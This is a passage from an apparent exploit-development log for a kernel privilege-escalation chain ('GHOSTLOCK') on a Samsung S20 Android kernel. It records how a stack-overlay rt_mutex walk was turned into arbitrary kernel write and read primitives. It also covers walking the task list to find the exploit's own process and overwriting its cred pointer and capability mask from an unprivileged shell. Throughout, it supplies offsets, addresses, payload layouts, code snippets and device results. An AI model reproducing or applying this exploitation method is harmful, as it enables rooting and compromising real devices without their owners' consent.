2. With the offset known, fire with `q[6]` = a real task and read the scratch
   page afterwards: that gives a clean pass/fail for "the erase ran" on a
   kernel we can instrument.
3. Then compare with the S20 behaviour and chase the clearing writer.

### 2026-11-09 (continued): the copy destination is the missing link

What the testbed established this pass:

- The stamping thread is the **same** as the futex waiter thread: the
  `do_ip_setsockopt` probe fires with tid == `waiter_tid` from the exploit
  log (e.g. `id-5672` / `waiter_tid=5672`).
- `setsockopt(IPPROTO_IP, MCAST_JOIN_SOURCE_GROUP, buf, 264)` returns
  `-1/EADDRNOTAVAIL(99)` on **both** devices. That error is the
  `greqs.gsr_group.ss_family != AF_INET` check *after* the copy, so the
  `copy_from_user` really executes on the GSI kernel too.
- Kprobe `%sp` is accepted and gives the frame pointer at
  `do_ip_setsockopt` entry (`sp=0xffffffc09f5cfd50` for one run). Reading
  `[sp-0x2000, sp)` and `[sp, sp+0x300)` of that live parked thread and
  searching for the planted `q0..q3` sentinel run found **nothing** — the
  264-byte `greqs` copy is not in the frames around that pointer.
- The choreography itself is clean: `rt_mutex_start_proxy_lock` enqueues
  the waiter (`parent_color == 1`), `remove_waiter` dequeues it, and no
  later `remove_waiter`/`rt_mutex_cleanup_proxy_lock` touches it.

Consequence: to place the overlay on the testbed we must first locate
`greqs`. The next step is to read the `do_ip_setsockopt` prologue and its
`__arch_copy_from_user` call site straight out of kernel text with the
`@ADDR` reader (the function is only ~0x1134 bytes) and disassemble it
offline; that gives the exact frame offset instead of a search.

Tooling added: `tools/tb_two.sh` (rmw + do_ip_setsockopt in one session,
no probe clobbering), `tools/tb_sp.sh` (`%sp` capture), plus the
`GHOSTLOCK_NOFIRE` parked-waiter mode and the setsockopt-return log.
Note for future flows: pass payload addresses to the device as **hex**
strings; decimal values made `strtoull(...,16)` overflow to
`0xffffffffffffffff` and silently planted garbage in one measurement.

## 2026-11-09: why the testbed cannot carry this overlay (and why z3q can)

Read `do_ip_setsockopt` straight out of the GSI kernel with the `@ADDR`
reader (prologue `sub sp, sp, #0x190`) and disassembled it with capstone.
The MCAST_JOIN_SOURCE_GROUP copy is at `+0x474`:

```
0xffffff8008f094c8 add  x0, sp, #0x20        ; &greqs
0xffffff8008f094cc mov  w2, #0x108           ; 264
0xffffff8008f094d0 bl   __arch_copy_from_user
0xffffff8008f094d8 ldrh w8, [sp, #0x28]      ; greqs.gsr_group.ss_family
```

A kprobe at `do_ip_setsockopt+0x474` reading `+0xa0(%sp)`, `+0xa8(%sp)`,
`+0xb0(%sp)`, `+0xb8(%sp)` shows exactly the planted q0..q3
(`ZP, 0, ZC, ZP`), so the overlay content is correct.

Geometry, n.b. offsets from the syscall's stack top SP0:

| kernel | do_ip_setsockopt frame | `greqs` | copy base | futex `rt_waiter` |
| --- | --- | --- | --- | --- |
| GSI 4.19.191 | 0x190 | `sp+0x20` | `SP0-0x170` | `SP0-0x338` |
| z3q 4.19.113 | — (+CFI springboards) | — | `SP0-0x3a0` | `SP0-0x320` |

On the GSI the copied buffer spans `[SP0-0x170, SP0-0x68)` and can never
reach a waiter at `SP0-0x338`; no `GHOSTLOCK_OFF` value helps, because the
offset only shifts the buffer *within* that frame. On z3q the Samsung
CFP_JOPP springboards on every indirect call add ~0x230 of frame depth, so
the same `setsockopt` lands at `SP0-0x3a0` and the waiter is inside the
264-byte window. That is why the port works on z3q and why the GSI can
only be used with a deeper carrier syscall (the upstream pselect route,
or `sendmsg` with a large control buffer) — to be measured the same way
with a `+offset(%sp)` probe at the copy site.

### 2026-11-09 (S20): six more fires, and the crash is not the kill

`tools/classify_r2.sh` fired six boots with `GHOSTLOCK_POISON_R=1`
(q[1] = `0xdead0000`, q[7] = mirror, so step [5] cannot fault on the lock).
The erase signature `0xdead0010` never appeared; five boots' first oops was
`AT VIRTUAL ADDRESS 0000000000000048` (`schedule+0x74`, `current == NULL`)
and one boot produced no oops at all.

Repeating the fire **without** `timeout -s KILL` (process left parked)
still took the device down within ~3 s (`boot1` empty, adb gone), so the
fatal state is created by the walk itself, not by `do_exit` on the
harness. Combined with the earlier discriminator (step [9] reaches
`wake_up_process(q[6])` on the unowned mirror), the picture is:

1. the overlay's lock word is read (mirror, unowned) — stamp is present;
2. step [7] still evaluates `RB_EMPTY_NODE(&waiter->tree_entry)` true;
3. the walk then enqueues the waiter into the mirror and wakes q[6];
4. the kernel dies seconds later in the scheduler with `current == NULL`.

Point 2 remains the single unexplained fact. Note (3): the walk leaves the
waiter linked in the fake lock's tree and leaves the task's
`pi_blocked_on` dangling, which is presumably what makes the later
scheduler crash inevitable.

### Hypothesis for the next session: the walk may not always target the
### stamped waiter

Two S20 observations that must be reconciled:

- With `q[6] = 0xdead0000`, step [9] faults at `0xdead08c8`, i.e. the walk
  used the **unowned mirror** as `lock` — which requires `waiter->lock`
  to be the planted q[7].
- With `q[1] = 0xdead0000` (POISON_R), one run reached
  `rb_erase_cached+0x20`, i.e. `RB_EMPTY_NODE` was **false**, and the
  node's `rb_right` was a stack-canary-looking value instead of the
  planted 0 — so in that run the erased node was a *real* tree node, not
  the stamped waiter.

That combination suggests the walked `task->pi_blocked_on` is not always
the stamped stack waiter: some runs walk a *different* dangling pi node
(e.g. a real waiter left in a live rt_mutex tree by the owner/requeue
threads). The stamped waiter is only hit when every step lines up, and
when it is hit the node reads as `RB_EMPTY` — the two cases are different
runs of the same binary.

Next probes to distinguish them:
1. Run with `q[6] = 0xdead0000` and `q[0] = 0xdead0001` and `q[2] = same`
   so that both "erase on our node" and "wake q6" are distinct fault
   addresses (`0xdead0010` vs `0xdead08c8`) in the same configuration.
2. Log the *task pointer* the walk operates on: on the S20 that needs a
   readable channel; the only one available is the oops register dump
   (`x19` = task at the fault), so force a fault in
   `rt_mutex_adjust_prio_chain` itself via `q[7]` = a page whose first
   word is 0 but whose `+0x20` is unmapped (a page-crossing fake lock),
   which faults at step [6] and dumps `x19`/`x21`/`x25` together.
3. Compare `x19` with the waiter task's tid from the log — if it is not
   the waiter thread, the choreography is racing in a way the port has
   not accounted for.

### 2026-11-09 (S20): page-crossing lock probe — the walk often does not run

`tools/s20_x6.sh` plants q[7] = the last mapped `.bss` page + 0xfe0
(`*(A) == 0`, `*(A+0x20)` in the next, unmapped page), so a stamped walk
must fault at step [6] and dump `x19`/`x21`/`x25`. Five boots:

| run | slide | first oops | x21 | x25 |
| --- | --- | --- | --- | --- |
| r1 | 0xc0000 | `0x5` in `_raw_spin_trylock` | 5 | `ffffff80180ebce0` |
| r2 | 0x58000 | `0x48` `schedule+0x74` | `ffffffff` | `ffffffc13a96eb2c` |
| r3 | 0x120000 | `0x48` | `ffffffff` | `ffffffc18567eb2c` |
| r4 | 0x30000 | `0x48` | `ffffffff` | `ffffffc1395d8fac` |
| r5 | 0x1d0000 | `0x48` | `ffffffff` | `ffffffc184f79eec` |

No run faulted at `A+0x20`, so in none of them did the walk read the
planted lock. r1 shows the `waiter->lock == 5` residue (the consumer's
`sched_nice`), r2-r5 die in the secondary `schedule` crash with no walk
evidence at all. Compare this with `GHOSTLOCK_POISON` (q[7] =
`0xdead0000`), which faulted at `0xdead0000` in 5/5 runs: the walk reads
the planted lock **when the planted value is a faulting one** and appears
not to when it is a valid address. That is not mechanistically possible
for one copy_from_user, so at least one of the two observation classes is
sampling a different state (different run, different dangle, or a walk
that never happened).

Practical conclusion: on z3q the choreography is not reproducible enough
to reason from single runs. A fire must be *classified* before its oops is
interpreted — `planted_used` (x21 == q7), `walk_ran` (any fault in
`rt_mutex_adjust_prio_chain`) and `dangle` (step [9] wake of q6) are three
separate facts and the current harness conflates them.

### 2026-11-09: unconditional halt wait does not change the landing rate

The consumer now waits for `slide_stamp_halted` with no short timeout (the
flag is only set after the stamper's last `setsockopt` returned, so it is
the real precondition for a consistent plant). Re-ran the page-crossing
probe over five boots: still `planted_used=no` in 5/5.

| run | slide | first oops | x21 | x25 |
| --- | --- | --- | --- | --- |
| r1 | 0xe8000 | `0x48` schedule | `ffffffff` | `ffffffc13bc9eb2c` |
| r2 | 0xc0000 | `0x5` trylock | 5 | `ffffff801888bce0` |
| r3 | 0x18000 | `0x48` | `ffffffff` | `ffffffc19e73bd6c` |
| r4 | 0x108000 | `0x5` trylock | 5 | `ffffff8018e73ce0` |
| r5 | 0x60000 | `0x48` | `ffffffff` | `ffffffc18586ccac` |

In the two `x21 == 5` runs `x25` is a vmalloc stack address with the same
low bits (`…ce0`, i.e. `SP0-0x320`) as in the stamped (`0xdead0000`)
runs, so the walked object is the same `rt_waiter` at the same frame
offset — the difference is only its contents: `lock` holds 5 instead of
the planted q[7]. Nothing in the overlay can write 5 there, and the
stamper is provably halted before the fire, so the miss is not the
freeze window; the copy simply did not land in that frame for that run.

Also re-checked the shipped `remove_waiter` (0xffffff8008147db4): it does
`mrs x20, SP_EL0` and `str xzr, [x20, #0x8f8]`, i.e. it clears
**current's** `pi_blocked_on`, not the waiter task's — the dangle model
used by the port is correct on this binary.

# SOLVED 2026-11-09: the write primitive fires on the S20

First confirmed end-to-end arbitrary write on the device, unprivileged
shell, with the shipped kernel:

```
boot0=acb95721-8758-4f77-8ae9-59537e464214      (stock UUID)
boot1=0080d30b-80ff-ffff-8ae9-59537e464214      (after the fire)
[4383][+] slide CHILD CONFIRMED write landed k=0
```

`0080d30b-80ff-ffff-…` is the little-endian rendering of the planted
`P = payload_p` (`0xffffff800bd38000` at slide 0x138000), i.e. step [7]'s
`rb_erase_cached` ran and its W1 store landed in `sysctl_bootid`. The
whole chain of earlier "no write" results was a **timing artifact**:

## Root cause

The consumer logged `slide consumer sched_setattr pre` (an `fsync`ed
write) *between* freezing the stamper and issuing `sched_setattr`. That
log takes ~1 ms. During it the stamped region sits on the waiter task's
kernel stack, and any EL0 IRQ on that CPU writes its entry frame and
handler frames over exactly that region. With ~250–500 Hz per-CPU
interrupts, a 1 ms window loses the stamp in roughly half of all runs —
which is the ~50 % "planted_used=no" rate measured with the
page-crossing probe, and the reason single fires were not reproducible.

## Fix

Move the log (and its fsync) **before** the freeze, so the sequence is
`log -> halt -> fire` and the halt→walk gap is microseconds:

```c
usleep(200);
{ /* log "pre" here, while the stamper is still refreshing the frame */ }
if (!NOFREEZE) { halted = 0; hold = 1; }
if (!NOFREEZE) { spin until halted; }
sched_setattr_tid(tid, 5);
```

Evidence that the stamp now lands: with the page-crossing fake lock
(q[7] = last `.bss` page + 0xfe0) the `waiter->lock == 5` residue
disappeared from five consecutive fires, and the validation payload
changed `boot_id` on the first try (above).

## What this unblocks

Q1 (erase) and the write primitive are now solved on hardware. The next
stages are the ones the port was built for: point W1 at
`random_table[8].data` to turn `boot_id` into the read primitive (Q2),
then the documented configfs-fops read window and `commit_creds(&init_cred)`.

## Post-fix status (2026-11-09)

Re-verified after the IRQ-window fix:

- Single fire, validation payload: write lands (2/2 valid boots;
  the one failure was a `slide=0` measurement taken while the device was
  still rebooting — the slide must be sanity-checked before firing).
- Full flow with a verified slide: the read-primitive fire lands
  (`boot_id = 00000000-0000-0000-98d9-e40a80ffffff`), the parent gets
  `READBACK CHANGED`, derives `base=ffffff8008200000 slide=0x180000`
  (matching perf) and **continues into the main route** — the device
  survives a successful fire, which it never did while stamps were being
  lost.
- The main route then enters KernelSnitch (`futex_init hashsize=0x800`,
  `target …`), which §6.2 already established is dead on this device. That
  is now the active blocker, not the slide or the write.

New knobs and behaviour added this pass:
- `slide_fire_idx`: each fire uses a **fresh mirror page**
  (`SLIDE_MIRROR_LOCK_IMAGE + slide + 0x1000*idx`) so a second walk in the
  same boot does not inherit the first walk's rbtree.
- `GHOSTLOCK_P2` / `GHOSTLOCK_C2`: per-fire (idx 1) P/C overrides so a
  second write is independently observable.
- `GHOSTLOCK_KEEPGOING=1`: continue after a successful fire (default still
  stops).
- A double fire with fresh mirrors still takes the device down; the
  single-fire path is unaffected (`fire_idx=0` adds 0x1000*0).

### Reliability and the next real blocker (2026-11-09)

Five fresh boots, single validation fire: **3/5 landed**
(`CHILD CONFIRMED`, boot_id becomes the planted `P`; the two failures
died inside `sched_setattr`, no readback). So the write primitive is real
but not yet deterministic; each attempt costs a boot.

Multi-fire in one boot is not yet working: a second fire with a fresh
mirror page (`slide_fire_idx`) and `GHOSTLOCK_KEEPGOING=1` still takes
the device down, even with `q[6] = init_task`. The single-fire path is
unaffected, so the state left by the first walk is what kills the second
one.

What this means for the chain: the primitive writes **pointers to
writable kernel memory only** (W1's value is `P`, and W2 then writes the
target `C` into `P+8`, so `P+8` must be writable). It cannot plant text
pointers, so a fake `file_operations` table cannot be built with it
directly. The documented chain needs a userspace-controlled physical
page whose contents (including text pointers) are supplied by EL0 and
only its *address* is installed with the primitive — the physmap page
KernelSnitch was meant to find. §6.2 showed KernelSnitch is dead on this
device, so the payload page is now the single blocker, exactly the
roadmap item of §6.5 (vmemmap route). The 16-byte read primitive
(`boot_id` serving memory at a writable `P`) is available and is the
natural tool for that route.

## SOLVED 2026-11-09 (second): multiple writes per boot

Two distinct writes in one boot, both confirmed by the child and by
`boot_id`:

```
fire0  boot_id=0080c60b-…
       buf q0=ffffff800bc68000 q2=… q7=ffffff800be68000 idx=0
second fire: re-plant
fire1  boot_id=00d0e60b-…
       buf q0=ffffff800be6d000 q2=… q7=ffffff800be69000 idx=1
[+] CHILD CONFIRMED write landed  (twice)
```

Two fixes were needed on top of the IRQ-window fix:

1. **`sched_nice` must change between fires.** `__sched_setscheduler`
   short-circuits when the policy and nice are unchanged, so a second
   `sched_setattr(tid, 5)` never reaches `rt_mutex_adjust_pi` — the walk
   simply does not run. The fire now uses `nice = 5 + fire_index`.
2. **A fresh mirror page per fire** (`slide_fire_idx`,
   `SLIDE_MIRROR_LOCK_IMAGE + slide + 0x1000*idx`): the first walk leaves
   the `rt_waiter` linked into the fake lock's rbtree, so reusing the same
   page makes the second walk operate on a stale tree.

Also: `GHOSTLOCK_P2`/`GHOSTLOCK_C2` give the second fire its own P/C, and
`GHOSTLOCK_KEEPGOING` lets a fire after a successful one still run.

## What the primitive can and cannot write

- `P = 0` is a valid payload: with `q0 = 0`, `rb_erase` takes the
  `parent == 0` branch, so **W1 writes 0 at C and W2 is skipped** (it
  writes the mirror root instead). That gives a clean zero-write.
- Any other `P` must have `P+8` writable, because W2 stores `C` there.
- Consequently the primitive can only place **pointers into writable
  kernel memory** (or zeros). It cannot plant text pointers, so a fake
  `file_operations` table has to be a page whose bytes EL0 supplies — the
  physmap payload page. With multi-fire and the 8-byte read primitive
  (`C = random_table[8].data`, `P = address`, boot_id returns the 8 bytes
  at `P` and clobbers `P+8` with `C`), the remaining work is to walk
  `init_task -> tasks -> our task -> mm -> page tables` to find the
  physical page behind a userspace-controlled pointer, then install it.

### Read chain scaffolding (2026-11-09)

`GHOSTLOCK_READLIST=a,b,c` fires once per address and reads each through
the boot_id gadget (`C = random_table[8].data`, `P = a_i`); the child's
per-fire `post-fire boot_id=…` line is the 8-byte value at `P` (the next
8 bytes are `C`). Struct offsets for the walk are in
`~/Development/s20u-ghostlock/pahole-dump` (shipped-kernel layout):
`task_struct.tasks=+0x500`, `.mm=+0x550`, `.pid=+0x600`,
`.cred=+0x7b8`, `.comm=+0x7c0`; `mm_struct.pgd=+0x58`; `cred.uid=+4`.

First read-chain run was invalidated by a `slide=0` measurement taken
while the device was still coming up (perf returned the link address
itself). The harness must sanity-check the slide before firing; a slide
of 0 is legal but must be cross-checked (e.g. pstore `Kernel Offset`).

## Read chain: first working walk (2026-11-09)

Shipped-binary offsets recovered by disassembly (not the pahole dump, which
is from the vendor build and is off by +0x40 for these fields):

| field | offset | evidence |
| --- | --- | --- |
| `task_struct.tasks` | 0x540 | `show_state_filter`: `ldr x21,[init_task,#0x540]`, `sub x8,x21,#0x540` |
| `task_struct.mm` | 0x590 | `get_task_mm`: `ldr x20,[x21,#0x590]` |
| `task_struct.cred` | 0x7f8 | `__arm64_sys_getuid`: `ldr x8,[current,#0x7f8]`, uid at +4 |
| `task_struct.comm` | 0x800 | `__set_task_comm`: `add x0,x20,#0x800`; `sched_show_task` |
| `init_task` | 0xffffff800ac2f980 | `show_state_filter` adrp/add |
| `memstart_addr` | 0xffffff800a4c04c0 | symbol table |

`GHOSTLOCK_CHAIN=1` walks `init_task.tasks` and matches the *comm* (the
exploit sets its main task to `glx9z3q` via `prctl(PR_SET_NAME)`, the
forked race child to `glxchild`), because there is no reliable direct
`p->pid` field in this build (`__task_pid_nr_ns` goes through
`thread_pid` at 0x6a8).

Observed walk on device:

```
CHAIN step=0 task=ffffffc0103a8000 val=ffffffc0103a8540   (next task node)
CHAIN step=1 task=ffffffc0103a8000 val=2f72650074696e69   ("init")
CHAIN step=0 task=ffffffc0103a8f40 val=ffffffc0103a9480
CHAIN step=1 task=ffffffc0103a8f40 val=646461657268746b   ("kthreadd")
```

Two systematic bugs found and fixed in the fire loop:
- `sched_nice = 5 + fire_index` hits 10 at the 6th fire, making
  `task->prio == 130` equal the planted `waiter->prio` and
  `rt_mutex_adjust_pi` early-returns; nice now alternates 5/6.
- the per-fire mirror page index runs past the zeroed `.bss` gap
  (~5 MB); it is now taken modulo 512.
- a fire that misses leaves the boot_id data slot on the previous
  address, so an exactly repeated readback is treated as a miss and the
  same step is retried (up to 4 times).

## Read chain walks the process list (2026-11-09, on device)

`GHOSTLOCK_CHAIN=1` now reads `init_task.tasks.prev` first (newest task),
then walks backwards. First two fires of a live run:

```
CHAIN start init=ffffff800ad2f980 va=0000007a44a33000 fires=4000
post-fire boot_id=00705688-c1ff-ffff-98d9-dc0a80ffffff
CHAIN step=0 val=ffffffc188567000 task=ffffffc188566ac0 done=0
post-fire boot_id=676c7863-6869-6c64-98d9-dc0a80ffffff
CHAIN step=1 val=646c696863786c67 task=ffffffc188566ac0 done=0   ("glxchild")
```

Both reads landed (the boot_id mirror shows the little-endian bytes of
the read qword, e.g. `676c7863...` = "glxc"). The first node is the
newest task, which is the race child; the parent (`glx9z3q`) follows it
in `tasks.prev` order.

Bug found in the walk: on a comm mismatch the code fed the *comm value*
back as the next list node (`node = v - tasks_prev`), producing a
wild address and a `Unable to handle kernel paging request`. Fixed by
keeping the actual `tasks` node address (`node = v`, `task = v -
0x540`) and using `node + 0x548` for the next `prev`.

Shipped-binary chain constants used: `tasks` 0x540, `tasks.prev` 0x548,
`mm` 0x590, `mm->pgd` 0x58, `comm` 0x800, `memstart_addr`
0xffffff800a4c04c0, `PGTABLE` 3-level VA39 (shifts 30/21/12).

## real_parent shortcut (2026-11-09)

Walking `init_task.tasks.prev` newest-first shows the race child first
(`glxchild`), so the exploit task is one `real_parent` hop away instead of
a multi-hundred-fire list walk. `real_parent` is the PORTING-verified
0x650 pair. Chain steps: node -> comm ("glxchild") -> real_parent ->
comm ("glx9z3q") -> mm -> pgd -> memstart_addr -> three page-table
levels -> payload physmap VA.

Observed on device (`log_20261109_201205`):

```
CHAIN start init=ffffff800acef980 va=00000079e1c28000 fires=4000
CHAIN step=0 val=ffffffc19ed2d180 task=ffffffc19ed2cc40 done=0
```

Then the kernel panicked inside the next walk with a non-canonical
address. That is a *missed stamp*, not a chain logic error: a fire whose
setsockopt frame was overwritten before the PI walk leaves stack residue
in the waiter's tree pointers and the rb walk chases it. The remaining
work is the timing problem in Q1 (halt handshake vs. EL0 IRQ window),
not address derivation.

## SELF_FIRE is unsound (2026-11-09)

`GHOSTLOCK_SELF_FIRE` makes the waiter fire `sched_setattr` on itself
inside `slide_stamp_halt`, right after the last `setsockopt` returned.
That does not remove the IRQ window; it creates a worse one: the firing
syscall's own kernel frames start at the same stack top and grow down
through the just-stamped region (`[SP0-0x230, SP0-0x128)`), so the PI
walk reads its own frames. On device the first such fire panicked with
`NULL pointer dereference at virtual address 0x1`.

Conclusion: the fire must run on a *different* thread than the stamp, so
the waiter's stamped region is untouched while the consumer's
`sched_setattr` walks it. The remaining Q1 problem is the cross-CPU gap
between the waiter's last `setsockopt` return and the consumer's walk
(~40% of fires land on an EL0 IRQ frame instead).

## The mirror page is not zeroed (2026-11-09, panic trace)

Single-fire read of the compiled-in mirror page
(`SLIDE_MIRROR_LOCK_IMAGE` = `_text` + 0x3d80000, slide 0x20000) returned

```
post-fire boot_id=00000000-ffff-ffff-ffff-ffffffffffff
```

i.e. the page starts with `0xffffffff00000000` / `0xffffffffffffffff`, not
zeros. The "symbol-free .bss gap is zeroed" assumption is false on this
build — the region is freed/stale memory by the time a userspace process
runs.

The panic that follows a second fire has a matching trace:

```
pc : rb_insert_color_cached+0x44/0x148
lr : rt_mutex_adjust_prio_chain+0x3f0/0x858
x21: ffffff800bee8000   (fake lock = mirror)
x1 : ffffff800bee8010   (waiters.rb_root)
x8 : 0000000004000200   (corrupted tree root read from the page)
```

So the *dequeue* (the W1/W2 write gadget) succeeds, and the walk then
dies in the *enqueue* phase because `rb_insert_color_cached` walks the
fake lock's non-zero tree root. The first fire survives only while the
stale page happens to have a usable root.

Implication: a lock page must be verified zero per boot before it is
used. `GHOSTLOCK_MIRROR=<hex VA>` now overrides the lock page (indexed
by the fire counter), so the flow becomes: one safe read of the
candidate page (a mapped page read never faults), then the chain in the
same boot using the verified page.

## `empty_zero_page` cannot be P (2026-11-09)

Control read of `empty_zero_page` (link `0xffffff800a4d3000`):

```
Unable to handle kernel write to read-only memory at virtual address ffffff800a6bb008
x0 = ffffff800a6bb000                      (P)
```

So the fire lands, and W2 (`*(u64 *)(P+8) = L`) faults because the zero
page's image mapping is read-only. Any read target P must be **writable
at P+8**; read-only image pages (rodata, empty_zero_page) are unusable
as P.

Practical consequence for finding a zero fake-lock page: the page must
be writable, mapped, and zero at `+0x10` (waiters root) and `+0x38`
(owner). .bss qualifies as writable, but the compiled-in mirror page is
not zero; a page must be verified with a single safe read on the test
boot before it is used for a fire.

## Verified-zero lock page: the chain reaches our task (2026-11-09)

A single safe read at `_text+0x4080000` (+slide) showed

```
post-fire boot_id=00000000-0000-0000-9859-de0a80ffffff
```

qword0 = 0 (page is zero) and qword1 = exactly the W2 plant `C`, which
both verifies the page and confirms the gadget's second store. Using that
page as `GHOSTLOCK_MIRROR` (indexed by fire counter) the chain ran four
consecutive fires without a panic:

```
CHAIN step=0 val=ffffffc13bce3300 task=ffffffc13bce2dc0
CHAIN step=1 val=646c696863786c67                      ("glxchild")
CHAIN step=2 val=ffffffc26a951e80                      (real_parent)
CHAIN step=3 val=0071337a39786c67                      ("glx9z3q")
CHAIN exploit task=ffffffc26a951e80 via real_parent
```

The fifth fire (next mirror page, idx 4) then faulted with a wild address.
Using one fixed page instead (`GHOSTLOCK_MIRROR_FIXED=1`) dies at the
*second* fire with `Oops - BUG: 0`, because the previous fire's enqueue
left a tree in the lock page. So: fresh page per fire is required, and
each page must be verified zero.

Remaining work: verify the .bss pages used for idx 1..N (or find a
contiguous zero region), and make the ~5th+ fire reliable enough to
finish mm -> pgd -> page tables -> payload physmap VA.

## Direct cred swap: the promising endgame (2026-11-09)

No page tables and no payload page are needed for root if the write gadget
can repoint the exploit task's `cred` at the real `init_cred`
(`SLIDE_INIT_CRED_IMAGE` = 0xffffff800a4d60d0):

- `task_struct.cred` is at 0x7f8 (`__arm64_sys_getuid`: `ldr x8,[x0,#0x7f8]`,
  uid at +4), `real_cred` at 0x7f0.
- `init_cred` is `const` and lives in read-only memory, so the simple two-store
  path (`*(L)=P`, `*(P+8)=L`) faults at `init_cred+8`. The one-store branch
  (`rb_left == NULL`) writes only `__rb_change_child`, i.e. `*(P+8) = rb_right`,
  so with `P = task+0x7e8`, `rb_right = &init_cred` the write lands exactly on
  `task->real_cred` (and `P = task+0x7f0` on `task->cred`).
- Chain phases on device now: 0 tasks.prev, 1 comm, 2 real_parent, 3 comm,
  4 write real_cred, 5 write cred, 6 verify read of `task->cred`.

Observed: the first four phases land (the log shows the exploit task found
via `real_parent`), then the write fire panics inside
`rb_erase_cached+0x188` with a write to `init_cred+0`. That PC is the
both-children branch (`rb_set_parent_color(tmp, parent, BLACK)`), which
requires `rb_left != NULL` — i.e. the stamp in effect at the write fire was
not the intended `{P=task+0x7e8, right=init_cred, left=0}`. Two real bugs
were fixed already (the write target was armed only after the fire, leaving
`P = 0`, which planted `init_cred` into the mirror root). The remaining
mystery: which field aliases the left child for the write stamp. Needs a
per-fire dump of the stamped qwords (shared memory, not a log write) to
resolve.

## Write-fire buffer is correct; the clobber is the IRQ (2026-11-09)

With `GHOSTLOCK_LOGBUF=1` the consumer dumps the buffer it is about to
hand to the PI walk:

```
BUF fire=3 ph=3 q0=ffffffc1baee1740 q1=0 q2=ffffff800ae2d998 q7=...263000
CHAIN exploit task=ffffffc1baee0f40 via real_parent
BUF fire=4 ph=4 q0=ffffffc1baee1728 q1=ffffff800a6360d0 q2=0 q3=q0 q4=q1 q5=0
```

The write-phase buffer is exactly the intended one-store shape
(`P = task+0x7e8`, `rb_right = &init_cred`, `rb_left = 0`), yet the walk
panicked in `rb_erase_cached+0x188` — the **both-children** branch — with
a write at `init_cred+0`. `rb_left` must have been non-NULL at walk time
and equal to `init_cred`, i.e. the kernel stack copy was overwritten
between the `setsockopt` and the walk by an EL0 IRQ frame whose saved
registers contained the q1 value. This is the same Q1 clobber as before,
not a logic error.

Consequence: with p(single clean fire) ≈ 0.6, a 7-fire chain lands a few
percent of boots; the burst observed is 4-5 consecutive clean fires. The
next reduction is to drop to five fires: four to locate the task, one
write of `task->cred = &init_cred` (current_cred uses `cred`, not
`real_cred`), and let the parent's `getuid()` be the verification.

## Why `cred = &init_cred` cannot work (2026-09-11 panic disassembly)

`rb_erase_cached+0x188` is `str x10,[x9]` — the instruction that stores the
node's `__rb_parent_color` into the *child* node after the parent's child
slot has been updated. So in the one-store branch the kernel still does

```
parent->rb_left/right = child      (writes child into parent_color+8)
child->__rb_parent_color = parent  (writes parent into child+0)
```

Both q0 (parent) and q2 (child) are *dereferenced for a write*, so any
value the gadget writes must itself be a writable kernel address.
`init_cred` is `const` in read-only memory, so it can be neither q0 nor
q2 without faulting. That is exactly what every attempt showed
(`write to read-only memory at init_cred+0` and `+8`).

Consequences for the endgame:

- Pointing `task->cred`/`real_cred` at `init_cred` is impossible with this
  gadget.
- The written value must be a writable kernel page. The only such page
  with a known address is a verified-zero image page (e.g.
  `_text+0x4080000`, proven writable and zero) — so a **fake cred must be
  built in that page**, and its pointer-only fields (`user_ns`, `user`,
  `group_info`, `security`) can be written with further gadget stores.
- Capability masks are plain bit values, not pointers, so they cannot be
  written directly; a fake cred built from a zero page has uid=0 and
  caps=0. That is uid 0 without capabilities, which is not usable root on
  this SELinux-enforcing build.

Verified-good state this run: the five-fire chain reaches the exploit task
on every boot that survives the stamp clobber (4/4 phases land; the 5th
fire is the write).

## Regression to bisect: child exits before the chain (2026-11-09)

After the cred-write work the child now frequently exits with status 255
right after its context line: no `waiter lock`/`requeue` log follows, and
the parent reports `child status=65280`. Nine consecutive boots with a
spurious `slide=0` oracle reading showed the same shape. The chain itself
is unchanged and still reaches the exploit task whenever the child gets
past setup (four clean fires, reproduced repeatedly).

Recent per-fire changes that must be bisected against this:
`WAITER_CORE=6` pinning, the SIGUSR1 handler install, the removed
SIGUSR1 wake, and the cred-write phases (which only run after step 3).

Known-good datapoints this session: `BUF fire=3 ph=3` read buffer and
`BUF fire=4 ph=4` write buffer both correct; the panic is always the
read-only `init_cred` store.

## 2026-11-09 (offline): the capability mask is writable, and the chain drops to four fires

No device was attached for this pass, so everything below is derived from the
shipped `vmlinux` (disassembly + RELA) and the previous session's device logs.
Nothing here is device-verified yet.

### The last blocker was mis-stated

The previous section concluded "capability masks are plain bit values, not
pointers, so they cannot be written directly". That is only true of the
*ivory-tower* form of the primitive. The erase stores `q0` itself
(`*(L) = q0`), so any 64-bit value that is also a **writable kernel address**
can be stored. The mask is then whatever the low 38 bits of that address are
(`cap_effective` is two u32s; caps 0..31 read `[cred+0x38]`).

`PAGE_OFFSET` is fixed at `0xffffffc000000000` (probe-verified, §7) and
`PAGE_OFFSET mod 2^38 == 0`, so

```
CAPS_VALUE_VA = 0xffffffc0ffffffff
caps          = 0xffffffc0ffffffff & 0x3fffffffff = 0x00000000ffffffff
```

i.e. **every capability in `cap_effective[0]`**, including `CAP_DAC_OVERRIDE`,
`CAP_SETUID/SETGID/SETPCAP`, `CAP_SYS_ADMIN`, `CAP_SYS_PTRACE`, `CAP_SYS_MODULE`.
The value and the W2 side-store (`value+8`) both land inside the fixed 16 GB
linear map (`0xffffffc000000000..0xffffffc400000000`), so neither store faults;
the price is one 8-byte collateral write at `phys ≈ memstart + 4 GB`.

Caps 32..37 (`CAP_MAC_ADMIN`, `CAP_SYSLOG`, …) live in `cap_effective[1]`,
which gets the high half of the address (`0xffffffc0`); bits 0..5 of that are
zero, so those six are not granted. `CAP_MAC_ADMIN` is what `setenforce`
needs, so SELinux still cannot be turned off this way.

### Offsets re-verified from the binary

| field | offset | evidence |
| --- | --- | --- |
| `cred->uid` | 4 | `__arm64_sys_getuid`: `ldr x8,[x8,#0x7f8]; ldr w8,[x8,#4]` |
| `cred->cap_effective` | 0x38 | `cap_capable`: `asr w8,w2,#5; ldr w8,[x8,#0x38]` |
| `cred->security` | 0x78 | `selinux_cred_getsecid`: `ldr x8,[x0,#0x78]; ldr w8,[x8,#4]` |
| `cred->user_ns` | 0x88 | `cap_capable`: `ldr x9,[x0,#0x88]; cmp x9,x1` |
| `task->cred` | 0x7f8 | `__arm64_sys_getuid` |
| `task->tasks` | 0x540 | `show_state_filter`: `ldr x21,[init_task,#0x540]; sub x8,x21,#0x540` |

`CRED_CAPS_OFF 40` in the old target header is `cap_inheritable`, not the
effective set; `CRED_CAP_EFF_OFF 0x38` is added next to it.

### Erase shape, re-derived from `rb_erase_cached`

`rb_erase_cached` at `0xffffff800994b89c`, node in `x0`, `rb_root_cached*` in
